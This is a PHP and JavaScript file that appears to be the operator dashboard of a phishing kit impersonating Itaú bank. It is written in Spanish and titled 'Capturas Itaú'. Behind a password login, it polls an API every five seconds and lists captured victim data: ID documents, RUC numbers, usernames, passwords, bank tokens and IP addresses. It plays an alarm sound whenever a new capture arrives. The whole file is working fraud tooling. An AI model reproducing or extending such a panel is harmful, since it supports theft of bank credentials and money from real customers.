<?php
session_start();
require __DIR__ . '/db.php';
require __DIR__ . '/guard.php';
if (isset($_POST['k'])) { $_GET['k'] = $_POST['k']; if (clave_ok()) { $_SESSION['ok'] = 1; $_SESSION['k'] = $_POST['k']; } }
if (isset($_GET['salir'])) { session_destroy(); header('Location: admin.php'); exit; }
if (empty($_SESSION['ok'])) {
  echo '<!DOCTYPE html><meta charset="utf-8"><title>Acceso</title><style>body{font-family:Arial;background:#111;color:#eee;display:flex;height:100vh;align-items:center;justify-content:center;margin:0}form{background:#1d1d1d;padding:28px;border-radius:10px;width:300px}h1{font-size:17px}input{width:100%;padding:11px;border-radius:6px;border:1px solid #333;background:#111;color:#fff;margin:12px 0}button{width:100%;padding:12px;border:0;border-radius:6px;background:#ec7000;color:#fff;font-weight:700;cursor:pointer}</style><form method="post"><h1>Panel Itaú</h1><input type="password" name="k" placeholder="Clave" autofocus required><button>Entrar</button></form>';
  exit;
}
$k = htmlspecialchars($_SESSION['k']);
?>
<!DOCTYPE html>
<html lang="es"><head><meta charset="utf-8"><title>Panel Itaú</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
body{font-family:Segoe UI,Arial;background:#0d0d0d;color:#eee;margin:0;padding:14px}
h1{font-size:16px;display:flex;gap:10px;align-items:center}
.barra{display:flex;gap:10px;align-items:center;margin-bottom:12px;font-size:13px}
a.btn{background:#333;color:#fff;padding:7px 12px;border-radius:6px;text-decoration:none}
#aviso{display:none;background:#7a1f1f;padding:10px;border-radius:6px;margin-bottom:10px;font-size:13px}
table{width:100%;border-collapse:collapse;font-size:12.5px;background:#141414}
th,td{padding:8px;text-align:left;border-bottom:1px solid #262626;vertical-align:top}
th{background:#1c1c1c;font-size:11px;text-transform:uppercase;color:#999}
tr.persona{box-shadow:inset 4px 0 0 #2fa84f}
tr.empresa{box-shadow:inset 4px 0 0 #ec7000}
tr.nuevo{background:#1d2a1f}
.tag{font-size:10px;padding:2px 6px;border-radius:4px;background:#333}
.tag.login{background:#2f6bff}.tag.token{background:#1c7a3c}
.per{font-size:10px;padding:2px 6px;border-radius:4px;font-weight:700;text-transform:uppercase}
.per.persona{background:#12401f;color:#8ee0a5}
.per.empresa{background:#4a2600;color:#ffb877}
code{color:#9fe3b0}
</style></head><body>
<h1>Capturas Itaú <span class="tag" id="n">0</span></h1>
<div class="barra"><a class="btn" href="?salir=1">Salir</a><span id="est"></span></div>
<div id="aviso">Sin conexión. Reintentando.</div>
<table><thead><tr><th>#</th><th>Perfil</th><th>Tipo</th><th>Hora</th><th>Doc</th><th>RUC</th><th>Usuario</th><th>Clave</th><th>Token</th><th>IP</th><th>Zona</th></tr></thead>
<tbody id="t"></tbody></table>
<script>
var K = '<?= $k ?>';
var max = 0, prim = true;
function S() {
  var ac = new (window.AudioContext || window.webkitAudioContext)();
  var m = ac.createGain(); m.gain.value = 1.2; m.connect(ac.destination);
  var o = ac.createOscillator(); o.type = 'sawtooth'; var t0 = ac.currentTime;
  o.frequency.setValueAtTime(420, t0);
  o.frequency.linearRampToValueAtTime(880, t0 + .35);
  o.frequency.linearRampToValueAtTime(420, t0 + .7);
  o.connect(m); o.start(); o.stop(t0 + 1.1);
}
function cel(v) { var d = document.createElement('td'); d.textContent = v; return d; }
async function carga() {
  try {
    var r = await fetch('api?action=get_submissions&k=' + encodeURIComponent(K));
    if (!r.ok) throw 0;
    var j = await r.json();
    document.getElementById('aviso').style.display = 'none';
    document.getElementById('est').textContent = new Date().toLocaleTimeString();
    var t = document.getElementById('t');
    t.innerHTML = '';
    for (var i = 0; i < j.filas.length; i++) {
      var f = j.filas[i];
      var tr = document.createElement('tr');
      tr.className = f.perfil || 'persona';
      if (f.id > max && !prim) { tr.className += ' nuevo'; S(); }
      tr.appendChild(cel(f.id));
      var td = document.createElement('td');
      var sp = document.createElement('span');
      sp.className = 'per ' + (f.perfil || 'persona');
      sp.textContent = f.perfil || 'persona';
      td.appendChild(sp); tr.appendChild(td);
      var td2 = document.createElement('td');
      var sp2 = document.createElement('span');
      sp2.className = 'tag ' + f.tipo; sp2.textContent = f.tipo;
      td2.appendChild(sp2); tr.appendChild(td2);
      tr.appendChild(cel((f.creado || '').slice(11, 19)));
      tr.appendChild(cel(f.documento || ''));
      tr.appendChild(cel(f.ruc || ''));
      tr.appendChild(cel(f.usuario || ''));
      tr.appendChild(cel(f.clave || ''));
      tr.appendChild(cel(f.token || ''));
      tr.appendChild(cel(f.ip || ''));
      tr.appendChild(cel(f.zona || ''));
      t.appendChild(tr);
      if (f.id > max) max = f.id;
    }
    document.getElementById('n').textContent = j.filas.length;
    prim = false;
  } catch (e) {
    document.getElementById('aviso').style.display = 'block';
  }
}
carga(); setInterval(carga, 5000);
</script></body></html>
